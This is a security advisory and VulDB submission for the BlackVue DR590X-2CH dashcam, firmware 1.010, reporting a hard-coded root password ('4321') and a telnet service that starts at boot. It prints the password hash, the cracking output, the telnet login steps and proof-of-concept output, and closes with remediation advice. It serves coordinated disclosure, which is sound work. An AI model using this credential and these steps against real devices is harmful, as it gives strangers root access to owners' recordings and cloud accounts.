# [CVE-TBD] BlackVue DR590X-2CH 1.010 Use of Hard-coded Credentials (CWE-798)

## VulDB Submission Fields

- Vendor: BlackVue (Pittasoft)
- Product: DR590X-2CH
- Version or Commit: 1.010 (multilanguage build, 2026-01-07)
- Vulnerability: Use of Hard-coded Credentials (CWE-798)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/blackvue-dr590x/02-static-root-credential-telnet
- Description:

```
A use of hard-coded credentials vulnerability was discovered in BlackVue DR590X-2CH firmware v1.010 (multilanguage build). The shipped root filesystem contains a static root password hash in /etc/shadow (root:$1$rXoFXyD.$bVM1PxURFGcSEI.SiBjLx.), which resolves to the four-digit password 4321, and the boot sequence starts the BusyBox telnet daemon through /etc/init.d/S50telnet (invoked by /etc/init.d/rcS) on TCP port 23 on every interface, including the camera's Wi-Fi access point at 10.99.77.1. An attacker within radio range of the access point (or on the LAN when the camera joins a network in station mode) can open a telnet session and authenticate as root with the static credential, because no per-device secret is generated and no INPUT firewall rule restricts port 23. Reproduction: telnet 10.99.77.1, log in as root with password 4321, and run id; the session reports uid=0(root). Impact: unauthenticated attackers on the local network obtain a root shell on the dashcam, which exposes configuration, recordings and cloud credentials and allows persistent code execution. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

The BlackVue DR590X-2CH root filesystem ships a static root password and enables the BusyBox
telnet server at boot. The `/etc/shadow` entry for `root` is
`$1$rXoFXyD.$bVM1PxURFGcSEI.SiBjLx.`, an MD5-crypt digest of the four-digit password `4321`.
`/etc/inittab` starts `/etc/init.d/rcS`, which runs every `/etc/init.d/S??*` script, and
`S50telnet` launches `/usr/sbin/telnetd` (a BusyBox applet) through `start-stop-daemon`. The
daemon listens on TCP port 23 on all interfaces. The dashcam's own access point is brought up at
10.99.77.1 by `/mnt/nand/System/do_ap.sh`; `main_app` only flushes the iptables filter table and
installs NAT/FORWARD rules, so no INPUT rule restricts port 23. Any host associated with the
camera's access point - or, in station mode, any host on the joined LAN - can therefore log in as
`root` with a credential that is identical on every device that runs this firmware.

### Affected Product and Firmware

- Vendor: BlackVue / Pittasoft (Korea)
- Product: DR590X-2CH (FHD 2-channel dashcam, Allwinner sunxi ARM32 platform)
- Firmware: v1.010, multilanguage build (`version.bin`: model `590X2`, config 1.070,
  build 2026-01-07)
- Firmware archive SHA-256: `b11e93953dfdbe0c6386ac1cf775cc09a0c0468b38cd7f6a901f12dac7b29b19`
- Vendor firmware page: `https://media.blackvue.com/download/dr590x-2ch-firmware-multilanguage/`
- Components:
  - `/bin/busybox` (BusyBox v1.26.2, ARM32 EABI5), SHA-256
    `6f929f9aafccb18f7b62a585ed14cabc729fa7de61abd2e776278d24a1bdea69`; provides both
    `telnetd` and `login`
  - `/etc/shadow`, SHA-256 `f8a1de58a2a54ec2cf5818dd0f2087058072707a38d0a0736645142821c80aa8`
  - `/etc/init.d/S50telnet` and `/etc/init.d/rcS` (root filesystem of the patch image)
- Network role: the device starts a WPA2 access point (`wlan0`, 10.99.77.1/24) at boot; the AP
  password is user-configurable, but the telnet root credential is not.

### Vulnerability Details and Root Cause

The root credential is part of the firmware image and is not derived from any device-specific
value:

```text
$ grep '^root:' /etc/shadow
root:$1$rXoFXyD.$bVM1PxURFGcSEI.SiBjLx.:10933:0:99999:7:::
```

The digest is an MD5-crypt (`$1$`) hash with salt `rXoFXyD`. It was recovered with John the
Ripper's `md5crypt` format and a public word list:

```text
$ john --format=md5crypt --wordlist=rockyou.txt root.hash
4321             (root)
$ john --show --format=md5crypt root.hash
root:4321:0:0:root:/root:/bin/sh
```

`/etc/passwd` gives `root` the `/bin/sh` shell, and the boot scripts start telnetd without any
opt-in:

```text
$ cat /etc/inittab
::sysinit:/etc/init.d/rcS
...
$ sed -n '1,12p' /etc/init.d/rcS
for i in /etc/init.d/S??* ;do
    ...
    $i start
done
$ cat /etc/init.d/S50telnet
TELNETD_ARGS=-F
...
start() {
      start-stop-daemon -S -q -m -b -p /var/run/telnetd.pid \
                        -x /usr/sbin/telnetd -- $TELNETD_ARGS
}
```

`main_app` brings the access point up with `do_ap.sh` (`ifconfig $1 10.99.77.1 up`) and configures
only NAT and FORWARD rules (`iptables -t nat -A POSTROUTING ...`, `iptables -A FORWARD ...`); it
does not filter traffic destined to the device itself. BusyBox `telnetd` binds an `AF_INET6`
socket on port 23 (dual-stack), so IPv4 clients on the AP can reach it.

### Verification

The vendor root filesystem was extracted from `patch_DR590X.img` and executed in an ARM32 chroot
(the vendor BusyBox and glibc 2.23). Starting the shipped init script and logging in produced:

```text
$ /etc/init.d/S50telnet start
Starting telnetd: OK
$ telnet 10.99.77.1
<device> login: root
Password: 4321
# id
uid=0(root) gid=0(root) groups=0(root),10(wheel)
# uname -a
Linux <device> 4.9.0 armv7l GNU/Linux
```

The same telnetd binary, init script and `/etc/shadow` are present in the firmware package that is
installed on the device, and the credential is identical across devices because it is not
regenerated at first boot.

### Proof of Concept and Reproduction

`poc.py` opens a TCP connection to port 23, completes the BusyBox login exchange with
`root`/`4321`, executes `id` and prints the result. It is non-destructive: it does not modify
configuration, recordings or firmware.

```text
$ python3 poc.py 10.99.77.1
[*] connected to 10.99.77.1:23
[*] login prompt received
[+] authenticated as root: uid=0(root) gid=0(root) groups=0(root),10(wheel)
```

The AP gateway address is 10.99.77.1 while the camera operates its access point; when the camera
joins an external network in station mode, the same service is reachable on the address the camera
obtains from that network.

### Impact

An attacker on the camera's access point (or on the LAN in station mode) obtains an interactive
root shell without any prior authentication beyond the static password. The shell exposes the
device configuration and SD-card recordings, the BlackVue Cloud credentials stored on the device,
and the ability to modify `/mnt/nand/System` (main_app, Boa, CGIs, init scripts), i.e. persistent
root code execution and complete loss of integrity, confidentiality and availability of the
dashcam. Because the credential is identical on every device of this firmware build, one recovered
password works against all of them.

### CWE and CVSS

- CWE-798: Use of Hard-coded Credentials
- CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8)
  - Attack Vector: Adjacent (the camera's Wi-Fi access point; the service is also reachable from
    the joined LAN in station mode)
  - Attack Complexity: Low, Privileges Required: None, User Interaction: None
  - Confidentiality/Integrity/Availability: High

### Related CVEs / Novelty Analysis

- CVE-2023-27746 (BlackVue DR750-2CH LTE) describes a weak default WPA2 passphrase; it is a
  different product, a different credential (the Wi-Fi passphrase) and a different attack
  (offline handshake cracking).
- Public forum posts for the older BlackVue DR500GW-HD mention root/`pt` over telnet on that
  model; the DR590X-2CH v1.010 uses a different credential (`4321`) and the issue is not covered
  by a CVE for this product.
- No CVE or VulDB entry describes the DR590X-2CH root credential or the
  boot-time telnet service.

### Suggested Remediation

- Remove or disable telnetd from the firmware, or bind it to a local/console-only interface.
- Replace the static root password with a per-device random credential provisioned at manufacture,
  or disable password login for root entirely.
- Add an INPUT firewall policy that rejects unsolicited connections to port 23 (and to any other
  management service that is not required on the AP interface).
- Rotate the credential on devices already in the field; the current hash is identical on all
  units of this build.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested
(`CVE-TBD`). This directory is the public advisory.
